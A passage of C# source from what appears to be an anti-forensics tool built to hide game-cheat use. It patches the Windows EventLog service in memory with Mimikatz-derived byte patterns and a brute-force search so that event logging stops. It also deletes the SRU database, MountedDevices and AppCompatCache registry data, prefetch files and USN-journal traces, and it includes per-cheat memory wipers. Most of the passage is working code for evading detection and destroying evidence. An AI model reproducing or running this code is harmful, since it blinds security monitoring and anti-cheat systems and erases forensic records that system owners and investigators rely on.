                    foreach (var (pat, trusted) in orderedPatterns)
                    {
                        // Scan all occurrences (important for short unverified patterns that
                        // may appear in multiple functions before the real target).
                        int searchFrom = 0;
                        bool patternHit = false;
                        while (true)
                        {
                            int offset = ScanPatternRaw(image, pat, searchFrom);
                            if (offset < 0) break;
                            searchFrom = offset + 1;

                            IntPtr addr = new IntPtr(modBase.ToInt64() + offset);

                            // For unverified patterns: gate on function boundary + near-CALL
                            // presence before we ever touch a byte. This prevents patching a
                            // mid-function sequence that could corrupt EventLog service state.
                            if (!trusted)
                            {
                                if (!IsAtFunctionBoundary(image, offset))
                                {
                                    Logger.File(string.Format("EVTPATCH  0x{0:X} skipped — not at function boundary", offset));
                                    continue;
                                }
                                bool hasCall = false;
                                for (int ci = offset; ci < Math.Min(offset + 60, image.Length - 1); ci++)
                                    if (image[ci] == 0xe8 || (image[ci] == 0xff && (image[ci+1] == 0x15 || image[ci+1] == 0xd0)))
                                    { hasCall = true; break; }
                                if (!hasCall)
                                {
                                    Logger.File(string.Format("EVTPATCH  0x{0:X} skipped — no CALL in first 60 bytes", offset));
                                    continue;
                                }
                            }

                            Logger.File(string.Format("EVTPATCH  Pattern hit  offset=0x{0:X}  len={1}  trusted={2}  patching...",
                                offset, pat.Length, trusted));

                            if (!VirtualProtectEx(hProc, addr, (UIntPtr)1, PAGE_EXECUTE_READWRITE, out uint oldProt))
                            { Logger.Fail("EVTPATCH  VirtualProtectEx failed: " + Marshal.GetLastWin32Error()); continue; }

                            byte orig = image[offset];
                            bool wrote = WriteProcessMemory(hProc, addr, new byte[]{ 0xC3 }, 1, out _);
                            VirtualProtectEx(hProc, addr, (UIntPtr)1, oldProt, out _);
                            if (!wrote) { Logger.Fail("EVTPATCH  WriteProcessMemory failed: " + Marshal.GetLastWin32Error()); continue; }

                            if (trusted)
                            {
                                // Original Mimikatz pattern — unique, no verification needed.
                                Logger.Ok(string.Format("EVTPATCH  Patched ✓  offset=0x{0:X}  build={1}", offset, build));
                                return true;
                            }

                            // Unverified pattern — SAFETY CHECK before we confirm.
                            // We already wrote 0xC3 above. Now verify it actually blocks writes.
                            // If wrong, we MUST restore the byte cleanly before moving on.
                            // IMPORTANT: we already checked IsAtFunctionBoundary before patching,
                            // so the worst case is a function that returns early — not a mid-write
                            // corruption. Still, restore as fast as possible if verify fails.
                            Thread.Sleep(30);
                            if (VerifyPatchBlocking())
                            {
                                Logger.Ok(string.Format("EVTPATCH  Patched ✓ (verified)  offset=0x{0:X}  build={1}", offset, build));
                                patternHit = true;
                                break;
                            }

                            // Wrong function — restore and try the next occurrence / next pattern.
                            Logger.File(string.Format("EVTPATCH  0x{0:X} wrong hit → restoring 0x{1:X2}", offset, orig));
                            VirtualProtectEx(hProc, addr, (UIntPtr)1, PAGE_EXECUTE_READWRITE, out oldProt);
                            WriteProcessMemory(hProc, addr, new byte[]{ orig }, 1, out _);
                            VirtualProtectEx(hProc, addr, (UIntPtr)1, oldProt, out _);
                        }
                        if (patternHit) return true;
                    }

                    // ── Phase 2: brute-force with live verification (unknown build) ─────────
                    Logger.File(string.Format("EVTPATCH  No known pattern matched wevtsvc.dll (build {0}) — entering brute-force...", build));
                    DumpEventPatternCandidates(image, build);
                    if (BruteForceAllFunctions(hProc, modBase, image, PAGE_EXECUTE_READWRITE)) return true;

                    Logger.Fail("EVTPATCH  Brute-force exhausted — target function not found on build " + build);
                    return false;
                }
                finally { CloseHandle(hProc); }
            }
            catch (Exception ex) { Logger.Fail("EVTPATCH  Exception: " + ex.Message); return false; }
        }

        /// Scan every function boundary in the DLL image and try patching each one.
        /// Saves the first 32 bytes of the winning function to the log for future pattern table entry.
        private static bool BruteForceAllFunctions(IntPtr hProc, IntPtr modBase, byte[] image, uint rwxProt)
        {
            // ── Pass 1: collect all candidates ──────────────────────────────────
            var candidates = new List<int>();
            for (int i = 16; i < image.Length - 50; i++)
            {
                if (!IsAtFunctionBoundary(image, i)) continue;
                byte b = image[i];
                if (b != 0x48 && b != 0x40 && b != 0x41 && b != 0x53 &&
                    b != 0x55 && b != 0x56 && b != 0x57) continue;
                bool hasCall = false;
                for (int j = i; j < Math.Min(i + 50, image.Length - 2); j++)
                {
                    if (image[j] == 0xe8 ||
                       (image[j] == 0xff && (image[j+1] == 0x15 || image[j+1] == 0xd0))) { hasCall = true; break; }
                }
                if (hasCall) candidates.Add(i);
            }

            int total = candidates.Count;
            Logger.Ok(string.Format(
                "EVTPATCH  ── Brute-force intercept started ──────────────────────────────"));
            Logger.Ok(string.Format(
                "EVTPATCH  Unknown wevtsvc.dll variant — scanning {0} function candidates.", total));
            Logger.File(
                "EVTPATCH  Each candidate is patched with RET, live-tested via EntryWritten");
            Logger.File(
                "EVTPATCH  callback, then restored if wrong. Estimated time: " +
                (int)Math.Ceiling(total * 0.08) + "–" + (int)Math.Ceiling(total * 0.28) + "s");
            Logger.File(
                "EVTPATCH  Please wait — do NOT close this window during the scan.");

            // ── Pass 2: patch → verify → restore ────────────────────────────────
            int tried = 0;
            foreach (int i in candidates)
            {
                tried++;
                if (tried == 1 || tried % 10 == 0 || tried == total)
                    Logger.File(string.Format("EVTPATCH  [{0}/{1}]  offset=0x{2:X}  testing...",
                        tried, total, i));

                IntPtr addr = new IntPtr(modBase.ToInt64() + i);
                byte orig = image[i];
                if (!VirtualProtectEx(hProc, addr, (UIntPtr)1, rwxProt, out uint oldProt)) continue;
                WriteProcessMemory(hProc, addr, new byte[]{ 0xC3 }, 1, out _);
                VirtualProtectEx(hProc, addr, (UIntPtr)1, oldProt, out _);
                Thread.Sleep(30);

                if (VerifyPatchBlocking())
                {
                    int dLen = Math.Min(32, image.Length - i);
                    var sb = new StringBuilder();
                    for (int k = 0; k < dLen; k++) sb.Append(image[i + k].ToString("x2")).Append(' ');
                    Logger.Ok(string.Format(
                        "EVTPATCH  ── Intercept complete ({0}/{1} tested) ─────────────────────────",
                        tried, total));
                    Logger.Ok(string.Format("EVTPATCH  FOUND   offset=0x{0:X}  pattern bytes:", i));
                    Logger.Ok("EVTPATCH          " + sb.ToString().Trim());
                    Logger.File("EVTPATCH  (Send the pattern line above to add it to the table for instant matching next run)");
                    return true;
                }

                VirtualProtectEx(hProc, addr, (UIntPtr)1, rwxProt, out oldProt);
                WriteProcessMemory(hProc, addr, new byte[]{ orig }, 1, out _);
                VirtualProtectEx(hProc, addr, (UIntPtr)1, oldProt, out _);
            }

            Logger.Fail(string.Format(
                "EVTPATCH  Brute-force complete — {0} candidates tested, none verified.", total));
            return false;
        }

        /// <summary>
        /// Fast verification using ManualResetEventSlim:
        /// - Write 1 test event
        /// - Wait UP TO 250ms for the EntryWritten callback to fire
        /// - Wrong function: callback fires in ~20-50ms → exits immediately → ~70ms total
        /// - Right function: callback never fires → waits full 250ms → ~280ms total
        /// Average brute-force candidate: ~70ms instead of ~870ms (12× faster).
        /// </summary>
        private static bool VerifyPatchBlocking()
        {
            try
            {
                using (var gate = new System.Threading.ManualResetEventSlim(false))
                using (var evtLog = new System.Diagnostics.EventLog("Application"))
                {
                    evtLog.EnableRaisingEvents = true;
                    evtLog.EntryWritten += (s, e) => gate.Set();

                    try { System.Diagnostics.EventLog.WriteEntry("Application", "ZTVerify",
                        System.Diagnostics.EventLogEntryType.Information, 0x7EEF); }
                    catch { /* blocked write may throw */ }

                    bool fired = gate.Wait(250); // exit as soon as event appears (or 250ms max)
                    Logger.File("EVTPATCH  Verify: fired=" + fired + " → " + (!fired ? "BLOCKED ✓" : "not blocked ✗"));
                    return !fired;
                }
            }
            catch { return false; }
        }

        private static uint GetServicePid(string name)
        {
            const uint SC_MANAGER_CONNECT  = 0x0001;
            const uint SERVICE_QUERY_STATUS = 0x0004;
            IntPtr hScm = OpenSCManager(null, null, SC_MANAGER_CONNECT);
            if (hScm == IntPtr.Zero) return 0;
            try
            {
                IntPtr hSvc = OpenService(hScm, name, SERVICE_QUERY_STATUS);
                if (hSvc == IntPtr.Zero) return 0;
                try
                {
                    int sz = Marshal.SizeOf(typeof(SERVICE_STATUS_PROCESS));
                    IntPtr buf = Marshal.AllocHGlobal(sz);
                    try
                    {
                        if (!QueryServiceStatusEx(hSvc, /*SC_STATUS_PROCESS_INFO=*/0, buf, (uint)sz, out _)) return 0;
                        return ((SERVICE_STATUS_PROCESS)Marshal.PtrToStructure(buf, typeof(SERVICE_STATUS_PROCESS))).dwProcessId;
                    }
                    finally { Marshal.FreeHGlobal(buf); }
                }
                finally { CloseServiceHandle(hSvc); }
            }
            finally { CloseServiceHandle(hScm); }
        }

        private static IntPtr FindModuleInProcess(IntPtr hProc, string modName, out uint modSize)
        {
            modSize = 0;
            EnumProcessModules(hProc, null, 0, out uint needed);
            if (needed == 0) return IntPtr.Zero;
            IntPtr[] mods = new IntPtr[needed / (uint)IntPtr.Size];
            if (!EnumProcessModules(hProc, mods, needed, out _)) return IntPtr.Zero;
            StringBuilder sb = new StringBuilder(512);
            foreach (IntPtr hMod in mods)
            {
                sb.Clear();
                GetModuleFileNameEx(hProc, hMod, sb, (uint)sb.Capacity);
                if (!sb.ToString().EndsWith(modName, StringComparison.OrdinalIgnoreCase)) continue;
                MODULEINFO mi;
                if (!GetModuleInformation(hProc, hMod, out mi, (uint)Marshal.SizeOf(typeof(MODULEINFO)))) continue;
                modSize = mi.SizeOfImage;
                return mi.lpBaseOfDll;
            }
            return IntPtr.Zero;
        }

        /// <summary>
        /// Raw byte scan — no function-boundary filter.
        /// Used for known Mimikatz patterns (20-38 bytes long; false-positive probability ≈ 0).
        /// This matches the behaviour of kull_m_patch_genericProcessOrServiceFromBuild exactly.
        /// <paramref name="startIndex"/> allows iterating all occurrences for short patterns.
        /// </summary>
        private static int ScanPatternRaw(byte[] haystack, byte[] needle, int startIndex = 0)
        {
            int limit = haystack.Length - needle.Length;
            for (int i = startIndex; i <= limit; i++)
            {
                bool match = true;
                for (int j = 0; j < needle.Length; j++) { if (haystack[i + j] != needle[j]) { match = false; break; } }
                if (match) return i;
            }
            return -1;
        }

        /// <summary>
        /// Boundary-filtered scan — only returns hits preceded by INT3/NOP padding.
        /// Used internally by <see cref="BruteForceAllFunctions"/> to filter candidates.
        /// </summary>
        private static int ScanPattern(byte[] haystack, byte[] needle)
        {
            int limit = haystack.Length - needle.Length;
            for (int i = 0; i <= limit; i++)
            {
                bool match = true;
                for (int j = 0; j < needle.Length; j++) { if (haystack[i + j] != needle[j]) { match = false; break; } }
                if (!match) continue;
                if (IsAtFunctionBoundary(haystack, i)) return i;
            }
            return -1;
        }

        /// <summary>
        /// Returns true if the bytes immediately preceding <paramref name="offset"/>
        /// indicate a function boundary: at least one INT3/NOP padding byte directly
        /// before the match, optionally preceded by more padding or prior-function code.
        /// This looser check handles builds where only 1–5 CC bytes separate functions.
        /// </summary>
        private static bool IsAtFunctionBoundary(byte[] image, int offset)
        {
            if (offset == 0) return true;
            // Walk back up to 16 bytes; we need at least one padding byte immediately
            // before the match (i.e. the byte at offset-1 must be CC/90/00).
            // After that first padding byte more code is fine — it's the previous function.
            byte prev = image[offset - 1];
            if (prev != 0xCC && prev != 0x90 && prev != 0x00) return false;
            // Confirmed: at least 1 padding byte directly precedes the match.
            return true;
        }

        /// <summary>
        /// Returns the x64 byte pattern for Channel::ActualProcessEvent that matches
        /// the given Windows build number, mirroring the EventReferences[] table in
        /// kuhl_m_event.c (x64 branch). Picks the highest entry whose build &lt;= current.
        /// trusted=true  → from the original Mimikatz table (battle-tested, no verification needed)
        /// trusted=false → pattern we added ourselves; requires live verification before accepting
        /// </summary>
        private static (byte[] pat, bool trusted) ChooseEventPattern(int build)
        {
            // Original Mimikatz table — Vista through Win10 2004 (builds ≤ 19041).
            // These have been validated across millions of installs; trust without verification.
            var trusted = new (int b, byte[] p)[]
            {
                (6000,  new byte[]{0x48,0x89,0x5c,0x24,0x08,0x57,0x48,0x83,0xec,0x20,0x48,0x8b,0xf9,0x48,0x8b,0xca,0x48,0x8b,0xda,0xe8}),                // Vista
                (7600,  new byte[]{0xff,0xf7,0x48,0x83,0xec,0x50,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x60,0x48,0x8b,0xda,0x48,0x8b,0xf9,0x48,0x8b,0xca,0xe8}), // 7
                (10240, new byte[]{0x48,0x8b,0xc4,0x57,0x48,0x83,0xec,0x50,0x48,0xc7,0x40,0xc8,0xfe,0xff,0xff,0xff,0x48,0x89,0x58,0x08}),                // 10 1507
                (14393, new byte[]{0x40,0x57,0x48,0x83,0xec,0x40,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x50,0x48,0x8b,0xda,0x48,0x8b,0xf9,0x48,0x8b,0xca,0xe8}), // 10 1607
                (16299, new byte[]{0x48,0x89,0x5c,0x24,0x08,0x57,0x48,0x83,0xec,0x40,0x48,0x8b,0xf9,0x48,0x8b,0xda,0x48,0x8b,0xca,0xe8}),                // 10 1709
                (17134, new byte[]{0x40,0x57,0x48,0x83,0xec,0x40,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x50,0x48,0x89,0x6c,0x24,0x58,0x48,0x89,0x74,0x24,0x60}), // 10 1803
                (17763, new byte[]{0x40,0x57,0x48,0x83,0xec,0x40,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x50,0x48,0x89,0x74,0x24,0x58,0x49,0x8b,0xf0,0x48,0x8b,0xfa,0x48,0x8b,0xd9,0x48,0x8b,0xca,0xe8}), // 10 1809
                (18362, new byte[]{0x40,0x57,0x48,0x83,0xec,0x40,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x50,0x48,0x89,0x74,0x24,0x58,0x49,0x8b,0x58,0x08,0x48,0x8b,0xf2,0x48,0x8b,0xf9,0x48,0x8b,0xca,0xe8}), // 10 1909
                (19041, new byte[]{0x48,0x89,0x5c,0x24,0x08,0x48,0x89,0x74,0x24,0x10,0x57,0x48,0x83,0xec,0x40,0x49,0x8b,0x58,0x08,0x48,0x8b,0xf2,0x48,0x8b,0xf9,0x48,0x8b,0xca,0xe8}),     // 10 2004 / 11 21H2
            };
            // Patterns we added for newer builds — NOT in original Mimikatz; require verification.
            var unverified = new (int b, byte[] p)[]
            {
                (20348, new byte[]{0x48,0x89,0x5c,0x24,0x08,0x48,0x89,0x6c,0x24,0x10,0x48,0x89,0x74,0x24,0x18,0x57,0x48,0x83,0xec,0x40}), // Server 2022
                (26100, new byte[]{0x48,0x89,0x5c,0x24,0x08,0x48,0x89,0x74,0x24,0x10,0x57,0x48,0x83,0xec,0x20}),                           // Win11 24H2
            };

            byte[] sel = null; bool isTrusted = false;
            foreach (var e in trusted)    { if (build >= e.b) { sel = e.p; isTrusted = true;  } }
            foreach (var e in unverified) { if (build >= e.b) { sel = e.p; isTrusted = false; } }
            return (sel, isTrusted);
        }

        /// <summary>
        /// Returns every known x64 pattern with a trusted flag.
        /// trusted=true  → original Mimikatz table (Vista–Win10 2004); skip verification.
        /// trusted=false → patterns we added for Server 2022 / Win11 24H2; must verify.
        /// </summary>
        private static IEnumerable<(byte[] pat, bool trusted)> AllEventPatterns()
        {
            // Original Mimikatz patterns — trusted, newest first
            var orig = new byte[][]
            {
                new byte[]{0x48,0x89,0x5c,0x24,0x08,0x48,0x89,0x74,0x24,0x10,0x57,0x48,0x83,0xec,0x40,0x49,0x8b,0x58,0x08,0x48,0x8b,0xf2,0x48,0x8b,0xf9,0x48,0x8b,0xca,0xe8}, // 19041
                new byte[]{0x40,0x57,0x48,0x83,0xec,0x40,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x50,0x48,0x89,0x74,0x24,0x58,0x49,0x8b,0x58,0x08,0x48,0x8b,0xf2,0x48,0x8b,0xf9,0x48,0x8b,0xca,0xe8}, // 18362
                new byte[]{0x40,0x57,0x48,0x83,0xec,0x40,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x50,0x48,0x89,0x74,0x24,0x58,0x49,0x8b,0xf0,0x48,0x8b,0xfa,0x48,0x8b,0xd9,0x48,0x8b,0xca,0xe8}, // 17763
                new byte[]{0x40,0x57,0x48,0x83,0xec,0x40,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x50,0x48,0x89,0x6c,0x24,0x58,0x48,0x89,0x74,0x24,0x60}, // 17134
                new byte[]{0x48,0x89,0x5c,0x24,0x08,0x57,0x48,0x83,0xec,0x40,0x48,0x8b,0xf9,0x48,0x8b,0xda,0x48,0x8b,0xca,0xe8}, // 16299
                new byte[]{0x40,0x57,0x48,0x83,0xec,0x40,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x50,0x48,0x8b,0xda,0x48,0x8b,0xf9,0x48,0x8b,0xca,0xe8}, // 14393
                new byte[]{0x48,0x8b,0xc4,0x57,0x48,0x83,0xec,0x50,0x48,0xc7,0x40,0xc8,0xfe,0xff,0xff,0xff,0x48,0x89,0x58,0x08}, // 10240
                new byte[]{0xff,0xf7,0x48,0x83,0xec,0x50,0x48,0xc7,0x44,0x24,0x20,0xfe,0xff,0xff,0xff,0x48,0x89,0x5c,0x24,0x60,0x48,0x8b,0xda,0x48,0x8b,0xf9,0x48,0x8b,0xca,0xe8}, // 7600
                new byte[]{0x48,0x89,0x5c,0x24,0x08,0x57,0x48,0x83,0xec,0x20,0x48,0x8b,0xf9,0x48,0x8b,0xca,0x48,0x8b,0xda,0xe8}, // 6000
            };
            foreach (var p in orig) yield return (p, true);

            // Our additions — NOT in original Mimikatz; must verify before accepting
            yield return (new byte[]{0x48,0x89,0x5c,0x24,0x08,0x48,0x89,0x6c,0x24,0x10,0x48,0x89,0x74,0x24,0x18,0x57,0x48,0x83,0xec,0x40}, false); // Server 2022 A
            yield return (new byte[]{0x48,0x89,0x5c,0x24,0x10,0x55,0x56,0x57,0x41,0x56,0x41,0x57,0x48,0x8b,0xec,0x48,0x83,0xec,0x40,0x4c,0x8b,0xfa,0x48,0x8b,0xf9}, false); // Server 2022 B
            yield return (new byte[]{0x48,0x89,0x5c,0x24,0x08,0x48,0x89,0x74,0x24,0x10,0x57,0x48,0x83,0xec,0x20}, false); // Win11 24H2 confirmed
            yield return (new byte[]{0x48,0x83,0xec,0x40,0x48,0x8b,0x41,0x10,0x49,0x8b,0xf8,0x48,0x8b,0xf2,0x48,0x8b,0xd9,0x48,0x8b,0xca,0xe8}, false); // Win11 24H2 candidate
            yield return (new byte[]{0x40,0x55,0x53,0x56,0x57,0x41,0x56,0x41,0x57,0x48,0x8b,0xec,0x48,0x83,0xec,0x40}, false); // Win11 24H2 candidate B
        }

        /// <summary>
        /// When no known pattern matches, scans the DLL image for x64 function prologues
        /// that resemble Channel::ActualProcessEvent and logs them as hex strings.
        /// Paste the [CANDIDATE] lines here to add a new pattern table entry.
        /// </summary>
        private static void DumpEventPatternCandidates(byte[] image, int build)
        {
            // The target function always ends with a near-CALL (0xE8) and is preceded by
            // a stack frame setup. We look for two hallmarks found across all known patterns:
            //   (a) SUB RSP, 0x40/0x50 sequences  → 48 83 EC 40 / 48 83 EC 50
            //   (b) the stack sentinel 0xFE 0xFF 0xFF 0xFF used in several builds
            // We log 32 bytes starting at each hit (enough to identify the prologue).
            var needles = new byte[][]
            {
                new byte[]{ 0x48, 0x83, 0xec, 0x28 },   // SUB RSP,28
                new byte[]{ 0x48, 0x83, 0xec, 0x30 },   // SUB RSP,30
                new byte[]{ 0x48, 0x83, 0xec, 0x38 },   // SUB RSP,38
                new byte[]{ 0x48, 0x83, 0xec, 0x40 },   // SUB RSP,40
                new byte[]{ 0x48, 0x83, 0xec, 0x48 },   // SUB RSP,48
                new byte[]{ 0x48, 0x83, 0xec, 0x50 },   // SUB RSP,50
                new byte[]{ 0x48, 0x83, 0xec, 0x60 },   // SUB RSP,60
                new byte[]{ 0x48, 0x83, 0xec, 0x70 },   // SUB RSP,70
                new byte[]{ 0xfe, 0xff, 0xff, 0xff },   // sentinel (-2 in stack slot)
            };

            var logged = new System.Collections.Generic.HashSet<int>();
            const int DUMP_LEN = 32; // bytes from function start

            foreach (var needle in needles)
            {
                for (int i = 0; i <= image.Length - needle.Length; i++)
                {
                    bool hit = true;
                    for (int j = 0; j < needle.Length; j++) if (image[i + j] != needle[j]) { hit = false; break; }
                    if (!hit) continue;

                    // Scan BACK from the sentinel to find the actual function start
                    // (first non-padding byte after a run of CC/90/00 padding)
                    int funcStart = i;
                    int padEnd = -1;
                    for (int k = i - 1; k >= Math.Max(0, i - 64); k--)
                    {
                        byte b = image[k];
                        if (b == 0xCC || b == 0x90 || b == 0x00) { padEnd = k; }
                        else { if (padEnd >= 0) { funcStart = padEnd + 1; } break; }
                    }

                    if (logged.Contains(funcStart)) continue;
                    logged.Add(funcStart);

                    int len = Math.Min(DUMP_LEN, image.Length - funcStart);
                    var sb2 = new StringBuilder();
                    for (int k = 0; k < len; k++) sb2.Append(image[funcStart + k].ToString("x2")).Append(' ');
                    Logger.File(string.Format("EVTPATCH  [FUNCSTART build={0} offset=0x{1:X}] {2}",
                        build, funcStart, sb2.ToString().Trim()));

                    if (logged.Count >= 20) goto done;
                }
            }
            done:
            Logger.File(string.Format("EVTPATCH  {0} function start(s) logged — add matching bytes as new pattern", logged.Count));
        }

        /// <summary>
        /// Returns the real Windows build number from the registry.
        /// Environment.OSVersion.Version.Build returns 9200 (Win8 shim) on Win10/11
        /// unless the exe has a proper compatibility manifest — registry is always accurate.
        /// </summary>
        private static int GetRealOsBuild()
        {
            try
            {
                using (var key = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows NT\CurrentVersion"))
                {
                    if (key != null)
                    {
                        var val = key.GetValue("CurrentBuildNumber");
                        if (val != null && int.TryParse(val.ToString(), out int b)) return b;
                    }
                }
            }
            catch { }
            return Environment.OSVersion.Version.Build; // fallback
        }

        // ════════════════════════════════════════════════════════════════════════
        // NETWORK / SYSTEM
        // ════════════════════════════════════════════════════════════════════════

        public static bool CleanNetworkStats()
        {
            // Rebuild SRU network stats by cycling DPS and clearing the SRU store.
            bool stopped = RunCmdWithResult("/c net stop DPS", "stop DPS");
            bool deleted = RunCmdWithResult("/c del /f /q C:\\Windows\\System32\\sru\\*.*", "clear SRU");
            bool started = RunCmdWithResult("/c net start DPS", "start DPS");
            return stopped && deleted && started;
        }

        public static bool CleanMountedDevices()
        {
            try
            {
                using (RegistryKey key = Registry.LocalMachine.OpenSubKey(
                    @"SYSTEM\MountedDevices", true))
                {
                    if (key != null)
                    {
                        foreach (var name in key.GetValueNames())
                        {
                            if (name.Contains("#{"))
                            {
                                try { key.DeleteValue(name); Logger.Reg("DEL    MountedDevices: " + name); }
                                catch { }
                            }
                        }
                    }
                }
            }
            catch { return false; }

            DeleteRegSubKey(Registry.LocalMachine,
                @"SYSTEM\ControlSet001\Control\Session Manager\AppCompatCache");
            DeleteRegSubKey(Registry.CurrentUser,
                @"SOFTWARE\Classes\Local Settings\Software\Microsoft\Windows\CurrentVersion\TrayNotify");
            return true;
        }

        public static bool CleanUsnJournal()
        {
            const int startupDelayMs = 0x4268;     // mirrors WinMain delay in reversed sample
            const int prefetchPasses = 6;          // multi-pass prefetch sweep
            const int prefetchPassDelayMs = 1000;  // ~1 second between passes

            try
            {
                Logger.File("USN    workflow start");
                Thread.Sleep(startupDelayMs);

                // Phase 1: prefetch sweep for DLLHOST.EXE-*.pf
                string prefetchPath = @"C:\Windows\Prefetch";
                int totalScanned = 0, totalMatched = 0, totalDeleted = 0;
                for (int pass = 1; pass <= prefetchPasses; pass++)
                {
                    int scanned = 0, matched = 0, deleted = 0;
                    if (Directory.Exists(prefetchPath))
                    {
                        foreach (var file in Directory.GetFiles(prefetchPath))
                        {
                            scanned++;
                            string name = Path.GetFileName(file);
                            if (!IsTargetDllhostPrefetchName(name)) continue;
                            matched++;

                            if (TryDeleteWithFallback(file, out string code, out string detail))
                            {
                                deleted++;
                                Logger.File("USN    remove ok: " + file);
                            }
                            else
                            {
                                Logger.File("USN    remove failed: " + file + " [" + code + "] " + detail);
                            }
                        }
                    }

                    totalScanned += scanned;
                    totalMatched += matched;
                    totalDeleted += deleted;
                    Logger.File("USN    prefetch pass " + pass + "/" + prefetchPasses +
                                " scanned=" + scanned + " matched=" + matched + " deleted=" + deleted);
                    if (pass < prefetchPasses) Thread.Sleep(prefetchPassDelayMs);
                }
                Logger.File("USN    prefetch summary scanned=" + totalScanned +
                            " matched=" + totalMatched + " deleted=" + totalDeleted);

                // Phase 2: A/B/A/B worker pattern
                string tempPath = Path.GetTempPath();
                string envTemp = Environment.GetEnvironmentVariable("TEMP");
                if (string.IsNullOrWhiteSpace(envTemp)) envTemp = tempPath;

                Task<UsnWorkerResult>[] tasks = new[]
                {
                    Task.Run(() => RunUsnWorker("A", tempPath)),
                    Task.Run(() => RunUsnWorker("B", envTemp)),
                    Task.Run(() => RunUsnWorker("C", tempPath)),
                    Task.Run(() => RunUsnWorker("D", envTemp)),
                };
                Task.WaitAll(tasks);

                int attempted = tasks.Sum(t => t.Result.Attempted);
                int removed   = tasks.Sum(t => t.Result.Removed);
                Logger.File("USN    workers summary removed=" + removed + " attempted=" + attempted);

                return true;
            }
            catch (Exception ex)
            {
                Logger.Fail("USN    workflow failed: " + ex.Message);
                return false;
            }
        }

        private static IEnumerable<string> GetFixedNtfsDriveRoots()
        {
            // Returns like "C:" "D:" (no trailing slash) — matches fsutil syntax.
            // Note: cannot `yield return` inside a try block that has a catch clause (CS1626),
            // so we build a list and return it.
            var roots = new List<string>();
            foreach (var di in DriveInfo.GetDrives())
            {
                try
                {
                    if (di.DriveType != DriveType.Fixed) continue;
                    if (!di.IsReady) continue;
                    // Only NTFS supports USN journal in the way we're targeting.
                    if (!string.Equals(di.DriveFormat, "NTFS", StringComparison.OrdinalIgnoreCase)) continue;
                    string name = (di.Name ?? "").Trim(); // e.g. "C:\\"
                    if (name.Length < 2) continue;
                    roots.Add(name.Substring(0, 2)); // "C:"
                }
                catch
                {
                    // ignore inaccessible drives
                }
            }
            return roots;
        }

        public static async Task<bool> CleanDnsAsync()
        {
            try
            {
                Logger.File("CMD    ipconfig /flushdns");
                var p = new Process
                {
                    StartInfo = new ProcessStartInfo("ipconfig", "/flushdns")
                    {
                        CreateNoWindow         = true,
                        UseShellExecute        = false,
                        RedirectStandardOutput = true,
                        RedirectStandardError  = true,
                    }
                };
                p.Start();
                // Read async before awaiting exit to prevent pipe-buffer deadlock
                var outTask = p.StandardOutput.ReadToEndAsync();
                bool finished = await Task.Run(() => p.WaitForExit(CmdTimeoutMs)).ConfigureAwait(false);
                if (!finished)
                {
                    try { p.Kill(); } catch { }
                    Logger.Fail("CMD    ipconfig /flushdns timed out");
                    return false;
                }
                string output = (await outTask.ConfigureAwait(false)).Trim();
                if (!string.IsNullOrEmpty(output)) Logger.File("OUT    " + output);
                return p.ExitCode == 0;
            }
            catch { return false; }
        }

        public static bool CleanGc()
        {
            GC.Collect();
            GC.WaitForPendingFinalizers();
            Logger.Info("GC collected");
            return true;
        }

        // ════════════════════════════════════════════════════════════════════════
        // MISC
        // ════════════════════════════════════════════════════════════════════════

        [DllImport("user32.dll")] private static extern bool OpenClipboard(IntPtr h);
        [DllImport("user32.dll")] private static extern bool EmptyClipboard();
        [DllImport("user32.dll")] private static extern bool CloseClipboard();

        public static bool CleanClipboard()
        {
            try
            {
                if (OpenClipboard(IntPtr.Zero))
                {
                    EmptyClipboard();
                    CloseClipboard();
                    Logger.File("CLEAR  Clipboard");
                    return true;
                }
                return false;
            }
            catch { return false; }
        }

        public static bool OverwriteMemory()
        {
            try
            {
                byte[] buf = new byte[1024 * 1024 * 10];
                using (var rng = new RNGCryptoServiceProvider()) rng.GetBytes(buf);
                Logger.Mem("Overwrite 10 MB stack buffer → NULL");
                buf = null;
                GC.Collect();
                return true;
            }
            catch { return false; }
        }

        // ════════════════════════════════════════════════════════════════════════
        // MEMORY CLEANERS (per cheat)
        // ════════════════════════════════════════════════════════════════════════

        public static bool CleanMem9Z()        { try { MemoryCleaner.ninez();     return true; } catch { return false; } }
        public static bool CleanMemSkript()    { try { MemoryCleaner.skript();    return true; } catch { return false; } }
        public static bool CleanMemHx()        { try { MemoryCleaner.hx();        return true; } catch { return false; } }
        public static bool CleanMemSusano()    { try { MemoryCleaner.susano();    return true; } catch { return false; } }
        public static bool CleanMemTz()        { try { MemoryCleaner.tz();        return true; } catch { return false; } }
        public static bool CleanMemMacho()     { try { MemoryCleaner.macho();     return true; } catch { return false; } }
        public static bool CleanMemRoblox()    { try { MemoryCleaner.CleanRobloxAndServices();    return true; } catch { return false; } }
        public static bool CleanMemEulen()     { try { MemoryCleaner.eulen();     return true; } catch { return false; } }
        public static bool CleanMemGosth()     { try { MemoryCleaner.gosth();     return true; } catch { return false; } }
        public static bool CleanMemKeyser()    { try { MemoryCleaner.keyser();    return true; } catch { return false; } }
        public static bool CleanMemRedEngine() { try { MemoryCleaner.redengine(); return true; } catch { return false; } }
        public static bool CleanMemZeroTrace() { try { MemoryCleaner.zerotrace(); return true; } catch { return false; } }

        /// <summary>Process image names (no .exe) permitted for panel raw/string memory wipe operations.</summary>
        private static readonly HashSet<string> WipeMemoryRawAllowlist = MemoryCleaner.BuildKnownRawWipeProcessAllowlist();

        private static string NormalizeRawWipeProcessName(string name)
        {
            if (string.IsNullOrWhiteSpace(name)) return "";
            string s = name.Trim();
